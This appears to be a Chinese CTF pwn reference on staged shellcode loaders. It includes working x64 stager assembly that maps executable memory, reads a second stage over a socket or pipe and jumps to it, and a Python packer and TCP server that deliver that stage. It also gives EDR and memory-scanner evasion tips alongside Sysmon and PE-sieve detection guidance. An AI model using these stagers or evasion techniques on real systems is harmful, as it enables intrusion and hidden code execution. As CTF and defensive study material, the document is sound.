---
title: "CTF Pwn - 分阶段 Shellcode Loader"
categories: ["pwn"]
topics:
  - "两段式 stager 与 stage2 分工"
  - "call/pop 与 lea 取址"
  - "长度前缀与 CRC32 校验"
  - "socket/文件/注册表取 stage2"
  - "MEM_IMAGE 与 MEM_PRIVATE 落点"
  - "stager 固定前导特征"
signals:
  - "溢出处可控字节不足 200，载荷明显分两次到达"
  - "进程内出现两块独立可执行区，第二块由 recv/ReadFile 写入"
  - "stager 前 4 字节是长度前缀，且随载荷内容变化"
  - "网络流为小包（<300B）紧跟一个大包，中间无协议头"
  - "注册表 Run 键或 %APPDATA% 下出现无扩展名二进制 blob"
  - "线程起始地址指向刚被改为 RX 的匿名页"
  - "Sysmon 事件 8 缺失，但进程可执行内存持续增长"
load_when: "溢出长度只够塞几十到两百字节、需要先执行一小段再动态拉取完整载荷时加载；也用于判断样本是 stager 还是完整 loader、以及 stage2 落点是否会被内存扫描抓到。"
---

# CTF Pwn - 分阶段 Shellcode Loader

> **适用版本**：Windows 10 19041–19045 / Windows 11 22621–26100；Ubuntu 22.04/24.04 x86_64；pwntools 4.11+
> **最后更新**：2026-12-13
> **覆盖**：stage1 体积预算、位置无关取址、传输协议与校验、stage2 落点选择、跳转时机、落地痕迹与检测侧证据
> **参考**：Microsoft Winsock/内存 API 文档、MITRE ATT&CK T1105/T1027、pwntools 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

分阶段载荷的第一判据永远是"字节预算"：可控长度小于一个完整 loader（Windows 侧 300 字节起，Linux 侧 100 字节起）时，作者只能写 stager。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 溢出长度 32–200 字节，且 exploit 里分两次 `send` | 典型两段式 | 抓第二次发送内容，长度/魔数对得上就是 stage2 |
| 内存出现两块可执行区，第二块起始无 `MZ` | stage1 分配、stage2 填入 | 记录第二块基址与大小，看是否页对齐 |
| 前 4 字节是长度前缀，谷内字节序随内容变 | 带长度头的协议 | 按前缀切包，校验后面 4 字节魔数 |
| 网络流：小包后紧跟大包，无 HTTP/TLS 头 | 裸 TCP 拉取 | Wireshark 跟随流，看 stage1 发出的是请求还是纯等待 |
| `%APPDATA%`/`%TEMP%` 下有 0 扩展名文件，大小与 stage2 一致 | 文件型分阶段 | 取文件算 CRC，比对内存中的第二段 |
| `HKCU\Software\<随机名>` 出现 `REG_BINARY` | 注册表型携带 | `reg query` 导出，比对前 4 字节 |
| 目标进程 `recv` 后 10ms 内出现 `VirtualProtect(...RX)` | 收到即执行 | 抓 `NtProtectVirtualMemory` 调用栈与长度 |
| Linux `read(0, ...)` 返回后立刻 `jmp` 到该缓冲 | 管道型 stager | `strace` 看 `read` 的长度参数与随后的 `mprotect` |
| 目标是 x86 进程或 ARM64 设备 | 寄存器宽度与系统调用路径不同，x64 版 stager 直接失效 | `IsWow64Process2` 判架构，再选 32 位版或 `svc #0` 版 |

补充判据：`strings` 里出现 `ws2_32.dll` 但导入表没有它 → 运行期 `LoadLibrary`；stage1 只有 3–5 个基本块且不含循环 → 它一定不做解密，只做搬运；`send` 的第一次内容长度固定（常见 4 或 8 字节）→ 那是在发 ACK 或请求序号。

## 核心知识点

### 2.1 stage1 的体积预算怎么算

stage1 要做四件事：取到自己的位置、拿到一个可写缓冲、读入 stage2、跳过去。Linux 上这四件事 40–60 字节就够；Windows 上因为要先解析 `kernel32`/`ws2_32` 的导出，通常 150–220 字节。

| 环节 | Linux 最小字节 | Windows 最小字节 | 压缩手段 |
| --- | --- | --- | --- |
| 取址 | 0（用 `lea rel`） | 0–6 | `lea rax,[rel $]` 或 `call/pop` |
| 分配缓冲 | 12（`mmap` 6 参） | 30（`NtAllocateVirtualMemory` 6 参） | 复用现有栈/堆，省掉分配 |
| 读入 | 10（`read`） | 28（`recv` 4 参）+ 解析 `recv` 约 80 | 复用已连接 fd / 用 `NtReadFile` |
| 跳转 | 2（`jmp r12`） | 2 | 跳转前清 `rax` |

预算紧张时优先砍"分配"：Linux 上把 stage2 读进栈（`sub rsp, 0x1000` 后 `read`），Windows 上读进已提交的 `.data` 段；代价是栈/数据段需要 `mprotect`/`VirtualProtect`，多一次调用但省下参数构造。次优先砍"取址"：`-f bin` 输出天然从 0 开始，若 loader 用 `mmap` 固定地址（`MAP_FIXED`）就不需要取址指令。

```asm
; Linux stage1：mmap RWX -> read(0) -> jmp，约 44 字节
BITS 64
_start:
    xor  edi, edi             ; addr = NULL
    mov  esi, 0x1000          ; len
    mov  edx, 7               ; PROT_READ|WRITE|EXEC
    mov  r10d, 0x22           ; MAP_PRIVATE|MAP_ANONYMOUS
    mov  r8,  -1
    xor  r9d, r9d
    mov  eax, 9               ; mmap
    syscall
    mov  r12, rax
    xor  edi, edi             ; fd = 0
    mov  rsi, r12
    mov  edx, 0x1000
    xor  eax, eax             ; read
    syscall
    jmp  r12
```

RWX 一步到位在 Ubuntu 默认策略下可用，但会命中 `auditd` 的 `mprotect`/`mmap` 可执行规则；改成 `PROT_READ|WRITE` + `mprotect(RX)` 多 12 字节，检测面小很多。

### 2.2 取址与位置无关：`call/pop` 仍是主流

`call/pop` 的编码是 `E8 00 00 00 00 5B`（6 字节），`call` 压入下一条指令地址，`pop rbx` 取出。优点是任何加载基址都能用；缺点是 `E8 00000000` 这 6 字节本身是多个 EDR 的"shellcode 前导"规则，命中率高。

`lea rax, [rel data]` 更干净（7 字节，`48 8D 05 xx xx xx xx`），前提是数据与代码在同一 blob 内且偏移在 ±2GB 内——`-f bin` 输出天然满足。`fnstenv`/`fstenv` 取址在 x64 上已不可用（指令被移除），只在 32 位老样本里见到，看到就按"2010 年代 shellcode"处理，其编码 `D9 74 24 F4` 也是经典 YARA 串。

```asm
; 两种取址在该 blob 内的字节对比
    call getpc                ; E8 00000000，6 字节，压入返回地址
getpc:
    pop  rbx                  ; 5B，rbx 指向 getpc
    lea  rsi, [rel payload]   ; 48 8D 35 xx xx xx xx，7 字节，无栈写入
```

栈上的取址要小心：如果 shellcode 是在异常处理链里被 `jmp` 进来的，`rsp` 可能没指向合法栈帧，`call` 会直接写坏。此时改用 `lea`，或用 `mov rbx, [rsp]` 前先确认 `rsp` 可读。

### 2.3 传输协议：长度前缀 + 魔数 + CRC

裸 TCP 没有消息边界，`recv` 返回短读是常态（可能只给 1 字节）。正确写法是循环读满 8 字节头 + 循环读满 `len` 字节体，两次都必须处理 `WSAEWOULDBLOCK`/`EINTR`。

头部布局建议固定 12 字节：`[u32 len][u32 magic][u32 crc32]`。`len` 用**小端**（x86 原生，省一条 `bswap`）；`magic` 取 `0xE1F7A3C9` 这类高低位混合值，避免 `00` 字节；`crc32` 覆盖 `len` 之后的全部内容，多项式 `0xEDB88320`（反射），初值 `0xFFFFFFFF`，末尾取反。

| 字段 | 偏移 | 长度 | 校验意义 |
| --- | --- | --- | --- |
| `len` | `+0x00` | 4 | 上限必须设（如 1 MiB），否则一个恶意长度就能耗尽内存 |
| `magic` | `+0x04` | 4 | 防止 stager 被当成别的协议误触发 |
| `crc32` | `+0x08` | 4 | 传输损坏/被中间盒截断时提前失败 |
| `payload` | `+0x0C` | `len` | stage2 本体 |

```asm
; 读满循环（读 4 字节长度前缀），rdi=fd, rsi=buf, rdx=need
read_exact:
    xor  r8d, r8d             ; 已读计数
.loop:
    mov  rdi, r13             ; fd
    lea  rsi, [rbx + r8]      ; buf + 已读
    mov  rdx, r12
    sub  rdx, r8              ; 剩余
    xor  eax, eax             ; read = 0
    syscall
    test rax, rax
    jle  .fail                ; 0 = EOF，负 = -errno
    add  r8, rax
    cmp  r8, r12
    jb   .loop
    ret
.fail:
    int3
```

校验放在**解密之前**的密文上意义不大（随机翻转照样过 CRC 的概率约 2^-32，够用），放在解密之后才能同时验证密钥。真正要防的是"校验失败但没人检查返回值"——CTF 里最常见的写法是算了 CRC 却不比较。

### 2.4 stage2 落点：栈、堆、映射区与 `MEM_IMAGE`

| 落点 | 权限来源 | 检测特征 | 适用场景 |
| --- | --- | --- | --- |
| 栈 | 栈本身 RW，需 `mprotect`/`VirtualProtect` 提权 | 栈页变成可执行，`/proc/pid/maps` 里 `[stack]` 带 `x` | 长度 < 4 KiB、一次性载荷 |
| 堆 | `malloc`/`HeapAlloc` 拿 RW，再改权限 | 堆区可执行，`PE-sieve` 报 "unmapped" | 需要多次分配、载荷较大 |
| 匿名映射 `MEM_PRIVATE` | `mmap`/`NtAllocateVirtualMemory` | 私有可执行页，最经典告警 | 通用，代价最小 |
| 文件映射 `MEM_IMAGE` | `NtCreateSection(SEC_IMAGE)` + `NtMapViewOfSection` | 看起来像正常模块，需比对 PE 头与磁盘文件 | 想混入模块列表，代价是多一次映射 |
| 已有模块的缝隙（hollowing） | 修改已映射 image | 内存与磁盘不一致，`PE-sieve` 的 "replaced" | 高级规避，步骤多 |

落点选择的本质是"选哪一种可执行页的告警最便宜"。`MEM_PRIVATE` + `PAGE_EXECUTE_*` 是所有内存扫描器的第一筛选项，但只要线程起始地址不在模块内，它照样被抓；`MEM_IMAGE` 能躲掉"私有可执行"这条，代价是 PE 头必须完整合法、节权限要与 `Characteristics` 一致，`PE-sieve` 会做映像与磁盘的逐节比对。

一个折中做法是 stage2 写进 `MEM_IMAGE` 区域的**空隙**（`SizeOfImage` 之后的对齐填充，或 `.text` 末尾未使用的对齐字节），权限本来就是 RX，不需要再改。代价是要精确计算偏移，写错就是 `0xC0000005`，而且 `PE-sieve` 的 "patched" 检查会发现 `.text` 与磁盘不一致。

### 2.5 跳转时机与指令缓存

x86 的 I-cache 与 D-cache 是一致的，写完再执行不需要 `FlushInstructionCache`；但这个习惯必须保留，因为 ARM64 上不刷就取到旧指令（`SIGILL` 或执行旧内容）。Windows 侧 `FlushInstructionCache(GetCurrentProcess(), base, size)` 是记录在案的 API，调用它本身也是一个行为特征——正常的 JIT 也会调，不算强信号。

跳转前必须确认三件事：目标页已是可执行权限、长度前缀已校验通过、目标不是 `NULL`。`jmp rax` 而 `rax` 是 `read` 的返回值（字节数，常为 0x1000）是经典翻车——跳到 `0x1000` 这种低地址，直接 `0xC0000005`。

```asm
    ; 跳转前的三项检查
    test r12, r12
    jz   bail                 ; 基址为 0
    cmp  r8, r12_len          ; 实际读到的字节数 vs 头部声明
    jne  bail
    mov  rax, r12
    add  rax, 0x0C            ; 跳过 12 字节头，指向 payload
    jmp  rax
```

另一个时机问题是"什么时候跳"：在 `recv` 返回后立刻跳，stage2 还没被 CPU 取指就可能被内存扫描线程扫到（扫描间隔通常 100–500ms）；把 `Sleep(2000)` 放在跳转前，反而给了扫描器更长的窗口。真正有效的不是延迟，而是让 stage2 在跳转前一直处于**加密态**（见 `pwn-shellcode-encrypted-loader.md`）。

### 2.6 落地痕迹：文件、注册表、网络、内存

四类痕迹的留存时间与可见性差别很大，选择携带方式就是选择"留哪一种证据"。

| 携带方式 | 落盘 | 可被谁看到 | 典型证据 |
| --- | --- | --- | --- |
| TCP/UDP 直连 | 否 | 网络设备、主机防火墙日志、`netstat` | 五元组 + 首包长度 |
| 文件 | 是 | AV 实时扫描、`$MFT`、`Sysmon 11` | 文件路径、创建时间、哈希 |
| 注册表 | 是（`hive`） | 注册表审计、EDR 的 reg 回调 | `CmRegisterCallback` 事件、键路径 |
| 环境变量/argv | 否 | 进程环境块、`ProcessHacker` | `PEB->ProcessParameters->Environment` |
| 管道/stdin | 否 | 父进程、`strace` | `read(0, ...)` 的时序 |

Sysmon 事件对齐：11 = `FileCreate`，12/13/14 = 注册表创建/设置/改名，3 = 网络连接，8 = `CreateRemoteThread`。分阶段载荷**不会**产生 8（它不用远程线程），所以"看到 3 和 11 但没有 8"本身就是特征。

Windows 侧还有一条常被忽略：`NtCreateSection` 带 `SEC_IMAGE` 时会走 `CiValidateImageHeader`，未签名映像在启用 HVCI/CI 的机器上直接失败（错误码 `0xC0000428`，`STATUS_INVALID_IMAGE_HASH`）。这决定了 `MEM_IMAGE` 落点在开了 HVCI 的 Win11 上实际不可用，得退回 `MEM_PRIVATE`。

## 攻击链与解题流程

### Step 1 确认字节预算

**目的**：把"能写多少字节"变成精确数字，决定 stage1 能放几个系统调用。

**命令**：

```bash
python3 - <<'PY'
# 输入：溢出偏移与可用长度；输出：stage1 预算表
avail = 120             # 改成实际可控字节数（0x20=32 这种写法也行）
print("stage1 预算:", avail, "字节")
print("Linux 四步链需要约 44-60 字节 ->", "可行" if avail >= 60 else "要砍步骤")
print("Windows recv 链需要约 150-220 字节 ->", "可行" if avail >= 220 else "改用 Linux 式/回调式")
PY
```

**失败分支**：`avail < 44` → 放弃完整 stager，改 egghunter 或"只做 `jmp rsp`"；如果偏移算错（多覆盖 8 字节导致崩溃在 `ret` 之前）→ 用 `gdb` 的 `pattern_create`/`pattern_offset` 重算，别硬调。

### Step 2 汇编 stage1

**目的**：产出可注入的扁平 blob，确认无重定位、无零长度段。

**命令**：

```bash
nasm -f bin -o stage1.bin stage1.asm
wc -c stage1.bin
objdump -D -b binary -m i386:x86-64 -M intel stage1.bin | head -30
xxd stage1.bin | head
```

**失败分支**：`error: instruction not supported in 16-bit mode` → 首行缺 `BITS 64`；`wc -c` 超过预算 → 砍掉 `mmap` 改用栈缓冲；`objdump` 里出现 `movabs` 绝对地址 → 检查是否把 `lea` 写成了 `mov rsi, label`。

### Step 3 打包 stage2

**目的**：给 stage2 加 12 字节头（长度/魔数/CRC），并生成可复现的包。

**命令**：

```bash
python3 packer.py stage2.bin > stage2.pkt
xxd stage2.pkt | head -2   # 前 12 字节应为 len|magic|crc
```

**失败分支**：`struct.error: argument out of range` → stage2 超过 4 GiB（不可能）或 `len` 用了有符号格式；CRC 校验侧不一致 → 确认两边都用反射多项式 `0xEDB88320` 且初值/结果取反一致。

### Step 4 端到端跑通

**目的**：在本地起服务端，验证 stage1 收满、校验通过、跳转执行。

**命令**：

```bash
# 终端 A：起一个只发一次的 server
python3 - <<'PY'
import socket, struct, zlib
payload = open("stage2.bin","rb").read()
hdr = struct.pack("<III", len(payload), 0xE1F7A3C9, zlib.crc32(payload) & 0xffffffff)
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 4444)); s.listen(1)
c, a = s.accept(); print("from", a)
c.sendall(hdr + payload); c.close()
PY
# 终端 B：把 stage1 注入目标并连回 127.0.0.1:4444
```

**失败分支**：目标 `recv` 超时（`WSAETIMEDOUT 10060`）→ 防火墙/绑定地址错，先 `nc -lvnp 4444` 验证连通；收到后崩溃在 payload 首字节 → 头部偏移算错，确认跳转目标是 `base+0x0C` 而非 `base`；`read` 返回 0（EOF）→ 服务端提前 `close`。

### Step 5 检测侧复核

**目的**：列出这套分阶段在目标机上留下的全部证据，判断是否需要换携带方式。

**命令**：

```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 200 |
  Where-Object { $_.Id -in 3,11,12,13,14,8 } |
  Select-Object TimeCreated,Id,@{n='Msg';e={$_.Message.Substring(0,120)}}
netstat -ano | Select-String ":4444"
```

**失败分支**：没有任何 3/11 事件 → Sysmon 未开网络/文件监控，改用 `netstat` + `Get-ChildItem $env:TEMP` 手工比对；`netstat` 显示连接已关闭 → 载荷用的是一次性连接，需在 `recv` 返回瞬间抓包（`pktmon` 或 Wireshark 常驻）。

## 常见变体与绕过

1. **环境变量携带**：stage2 放 `PEB->ProcessParameters->Environment`，stage1 只做 `GetEnvironmentVariableA` + 跳转。适用条件是父进程可控；差异是零落盘，但环境块在进程生命周期内一直存在，内存扫描能直接 dump。
2. **注册表携带**：`HKCU\Software\Classes\CLSID\{随机}` 存 `REG_BINARY`，`RegQueryValueExA` 读出。适用条件是用户态权限；差异是会触发注册表审计（Sysmon 12/13），且键值长期残留。
3. **文件落地后自删**：写 `%TEMP%\<8位随机>.tmp`，`CreateFile` 读入后 `DeleteFile`。差异是 `Sysmon 11` 与 `$MFT` 都留痕，自删只删目录项不擦数据。
4. **复用已连接 fd**：不初始化 winsock，直接对继承的 socket 句柄 `recv`。省掉 `LoadLibrary`/`WSAStartup` 约 120 字节，代价是必须由 loader 传入句柄（`NtCreateThreadEx` 的第 5 参）。
5. **三段式**：stage1 只 `mmap`，stage2 负责读，stage3 才是功能。好处是 stage1 可缩到 20 字节；坏处是两次跳转，任何一段校验失败都静默死掉。
6. **无长度前缀**：靠 `recv` 返回 0 或超时判定结束。省 12 字节，但 TCP 分片下极不可靠，只在本地管道场景能用。
7. **DNS/ICMP 隧道**：stage2 拆进 TXT 记录或 ICMP payload。差异是绕过 TCP 阻断，但查询频率与大小分布是强特征（单标签 > 60 字节即异常）。
8. **APC 注入式执行**：stage1 只 `QueueUserAPC` 把 stage2 地址挂到目标线程，不跳转。差异是不产生新线程，执行发生在目标线程的下一次可警报等待。
9. **原地拼接**：stage1 与 stage2 在同一块内存，stage1 末尾用 `jmp` 落到紧随其后的 stage2。省一次分配，但要求一次发送完，失去"分阶段"的意义。
10. **`memfd`/匿名文件承载**：Linux 下 `memfd_create` 建匿名文件写入 stage2，`fexecve`/`execveat` 执行。差异是完全不落盘，证据变成 `/proc/pid/exe` 的 `(deleted)` 链接。

## 工具与脚本模板

- **nasm 2.16+**：`-f bin` 出扁平 blob，`-l` 出带偏移的列表文件。
- **pwntools 4.11+**：`remote()`/`process()` 的 `recvall(n)` 精确读满，`tube.recvuntil` 做魔数同步。
- **socat / ncat**：`socat -v TCP-LISTEN:4444,reuseaddr,fork FILE:stage2.pkt`。
- **xxd / hexdump**：核对头部 12 字节与长度字段。
- **objdump / rizin**：`rizin -a x86 -b 64 -qc 'pd 30' stage1.bin`。
- **gdb + pwndbg**：`catch syscall read`，看每次 `read` 的返回长度。
- **Wireshark**：`tcp.port==4444 && tcp.len>0`，看首包与次包的分界。
- **Sysmon 15+**：事件 3/11/12/13/14 联合定位携带方式。
- **PE-sieve**：`/dm` 模式报 `unmapped` 可执行区与 `patched` 模块。
- **Process Hacker**：看目标进程的 `Private` 可执行区与线程起始地址。
- **auditd**：`-a always,exit -F arch=b64 -S read -F fd=0`，抓 stdin 型 stager。
- **capa**：`capa -f stage1.bin`，识别 `read` + `jmp` 的 stager 能力组合。

打包与本地服务端一体脚本（Python 3，中文注释，可直接改用）：

```python
#!/usr/bin/env python3
# 用途：把 stage2 打成 12 字节头的包，并本地起一次性 TCP 服务端
# 输入：stage2.bin（原始载荷）
# 输出：stage2.pkt（len|magic|crc|payload），stdout 打印头部字段
import socket, struct, sys, threading, zlib

MAGIC = 0xE1F7A3C9
MAXLEN = 1 << 20          # 上限 1 MiB，防止恶意长度耗尽内存

def pack(payload: bytes) -> bytes:
    if len(payload) > MAXLEN:
        sys.exit("stage2 过大: %d > %d" % (len(payload), MAXLEN))
    crc = zlib.crc32(payload) & 0xFFFFFFFF   # 反射多项式 0xEDB88320
    # 小端三连：长度、魔数、CRC；stager 侧按同样偏移解析
    return struct.pack("<III", len(payload), MAGIC, crc) + payload

def serve(pkt: bytes, port: int = 4444) -> None:
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port))
    s.listen(1)
    print("[*] listening on 0.0.0.0:%d, pkt=%d bytes" % (port, len(pkt)))
    conn, addr = s.accept()
    print("[+] connection from %s:%d" % addr)
    conn.sendall(pkt)          # sendall 负责分片，stager 侧必须循环读满
    conn.close()

if __name__ == "__main__":
    payload = open("stage2.bin", "rb").read()
    pkt = pack(payload)
    print("[*] len=0x%X magic=0x%08X crc=0x%08X" %
          (len(payload), MAGIC, struct.unpack("<I", pkt[8:12])[0]))
    open("stage2.pkt", "wb").write(pkt)
    serve(pkt)
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 头部按大端解析 | 长度变成 16 MiB 级，`recv` 卡死或分配失败 | `xxd` 看前 4 字节，与服务端 `struct.pack("<I")` 比对 |
| 只调一次 `recv` 就跳转 | 执行后立刻崩，payload 前几字节是垃圾 | `strace`/`bpftrace` 看 `read` 返回值是否小于请求长度 |
| 跳转目标含头部 | 开头 12 字节被当指令执行 | 反汇编 `base` 处，首个字节应是 payload 首字节而非长度低字节 |
| stage2 落栈但未 `mprotect` | 写成功、执行时 `SIGSEGV`（NX） | `cat /proc/pid/maps` 看 `[stack]` 权限是否有 `x` |
| 忽略 `read` 的 `-EINTR` | 偶发只读一半，重跑又正常 | 在 `read` 后加 `cmp rax,-4; je retry`，或用 `SA_RESTART` |
| CRC 计算覆盖了头部 | 校验恒失败，stager 静默返回 | 服务端与 stager 各打印一次 CRC，逐字节比对范围 |
| `NtCreateThreadEx` 起线程但参数传 `0` | 线程入口 = 镜像基址，秒崩 | 单步看第 4 参（`r9`）是否为 stage2 地址 |
| 一次性 `connect` 失败无重试 | 目标侧网络抖动即失败 | 加 3 次重试 + 指数退避，日志里打印 `WSAECONNREFUSED 10061` |

## 进阶方向

1. **协议级隐蔽**：把 stage2 塞进正常协议的字段（HTTP `Cookie`、DNS `TXT`、SMB `Trans2`），读 MITRE ATT&CK 的 T1071 系列与 `Cobalt Strike` 的 malleable profile 设计。
2. **分片与乱序**：stage2 拆成 N 片，每片单独校验，缺片则等待；难点是状态机要放在 stage1 里，字节预算爆炸，通常需要 stage1 先拉一个"二级 stager"。
3. **内存落点的对抗**：研究 `MEM_IMAGE` 缝隙写入与 `PE-sieve`/`Moneta` 的映像比对算法，读 hasherezade 的 pe-sieve 源码里 `hollowing` 检测实现。
4. **硬件辅助检测**：Intel PT / ETW 的 `Microsoft-Windows-Kernel-Process` 能记录页错误与取指，理解"第一次执行可写页"的取指中断模型。
5. **WoW64 与跨架构**：32 位 stager 拉 64 位 stage2 时，`Heaven's Gate` 的段切换与栈切换顺序，以及 24H2 的转换层重写后的差异。

## 参考来源

- [Microsoft — recv 函数文档（短读与返回码）](https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-recv) （访问于 2026-12-13）
- [Microsoft — FlushInstructionCache](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache) （访问于 2026-12-13）
- [Microsoft — GetProcAddress（运行期解析导出）](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress) （访问于 2026-12-13）
- [MITRE ATT&CK — T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) （访问于 2026-12-13）
- [MITRE ATT&CK — T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/) （访问于 2026-12-13）
- [pwntools 文档（tube/recvall 语义）](https://docs.pwntools.com/en/stable/) （访问于 2026-12-13）
- [Linux man-pages — recv(2)](https://man7.org/linux/man-pages/man2/recv.2.html) （访问于 2026-12-13）
- [hasherezade/pe-sieve — 内存区扫描与映像比对](https://github.com/hasherezade/pe-sieve) （访问于 2026-12-13）
- [Microsoft Sysinternals — Sysmon 事件参考](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
